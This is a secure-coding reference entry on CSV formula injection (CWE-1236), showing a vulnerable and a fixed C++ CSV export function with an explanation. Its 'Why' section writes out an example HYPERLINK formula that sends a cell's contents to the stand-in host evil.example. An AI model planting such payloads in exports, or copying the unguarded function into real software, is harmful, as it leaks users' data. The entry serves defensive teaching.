# CWE-1236
applicability: native
context: Hand-written CSV export in C++

## Vulnerable
```cpp
// Quotes the field and doubles any " inside it (RFC 4180).
std::string csvField(std::string_view s) {
>>>     std::string out = "\"";
    for (char c : s) {
        if (c == '"') out += '"';
        out += c;
    }
    return out + "\"";
}

void exportTickets(std::ostream& os, const std::vector<Ticket>& tickets) {
    os << "id,customer_email,subject,amount\r\n";
    for (const Ticket& t : tickets)
        os << t.id << ',' << csvField(t.customerEmail) << ','
           << csvField(t.subject) << ',' << t.refundCents / 100.0 << "\r\n";
}
```

## Secure
```cpp
// Quotes the field, doubles any " inside it, and neutralizes spreadsheet formulas.
std::string csvField(std::string_view s) {
    std::string out = "\"";
+++     if (!s.empty() && std::string_view("=+-@\t\r").find(s.front()) != std::string_view::npos)
+++         out += '\'';  // shown as text, not run as a formula
    for (char c : s) {
        if (c == '"') out += '"';
        out += c;
    }
    return out + "\"";
}

void exportTickets(std::ostream& os, const std::vector<Ticket>& tickets) {
    os << "id,customer_email,subject,amount\r\n";
    for (const Ticket& t : tickets)
        os << t.id << ',' << csvField(t.customerEmail) << ','
           << csvField(t.subject) << ',' << t.refundCents / 100.0 << "\r\n";
}
```

## Why
`csvField` escapes CSV correctly, so a subject can't break out of its cell. That doesn't help here: `"=HYPERLINK(""https://evil.example/?d=""&B2,""Open"")"` is still a formula once Excel has removed the quotes, and it runs when someone opens the export.

## Fix
The function now puts `'` in front of any text field that starts with `=`, `+`, `-`, `@`, tab or CR, inside the quotes, so the spreadsheet shows the value as text. The numeric `id` and amount are written directly, not through `csvField`, so negative amounts stay numbers. (UTF-8 full-width forms such as `＝` start with a multibyte sequence; compare the first code point too if your users' spreadsheets accept them.)
